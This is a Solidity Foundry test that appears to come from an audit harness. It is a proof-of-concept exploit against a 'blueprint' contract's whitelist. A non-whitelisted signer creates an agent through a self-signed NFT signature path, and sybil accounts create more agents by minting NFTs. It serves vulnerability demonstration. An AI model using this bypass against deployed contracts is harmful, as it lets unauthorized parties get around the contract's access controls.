// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = _setupNFT();

        uint256 bypassPk = 0xB0B;
        address bypassSigner = vm.addr(bypassPk);
        _attacker(bypassSigner);
        assertFalse(blueprint.isWhitelistUser(bypassSigner), "signer unexpectedly whitelisted");
        _bypassSig(nft, bypassPk, bypassSigner);

        _sybil(nft, 0xA11CE, 2);
        _sybil(nft, 0xBEEF, 3);

        _impact("agents_created", 3);
    }

    function _setupNFT() private returns (MockERC721 nft) {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
    }

    function _bypassSig(MockERC721 nft, uint256 pk, address signer) private {
        uint256 tokenId = 1;
        nft.mint(signer, tokenId);

        bytes32 pid = keccak256("bypass");
        string memory prop = "proposal";
        string memory url = "url";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            pid,
            prop,
            address(0),
            url,
            sig,
            tokenId
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(signer) != bytes32(0),
            "bypass agent not created"
        );
        assertFalse(blueprint.isWhitelistUser(signer), "whitelist unexpectedly updated");
    }

    function _sybil(MockERC721 nft, uint256 pk, uint256 tokenId) private {
        address user = vm.addr(pk);
        _attacker(user);
        assertFalse(blueprint.isWhitelistUser(user), "sybil user unexpectedly whitelisted");

        nft.mint(user, tokenId);
        bytes32 pid = keccak256(abi.encode("sybil", tokenId));

        vm.prank(user);
        blueprint.createAgentWithNFT(pid, "proposal", address(0), "url", tokenId);

        assertTrue(
            blueprint.getLatestDeploymentRequestID(user) != bytes32(0),
            "sybil agent not created"
        );
        assertFalse(blueprint.isWhitelistUser(user), "whitelist unexpectedly updated");
    }
}
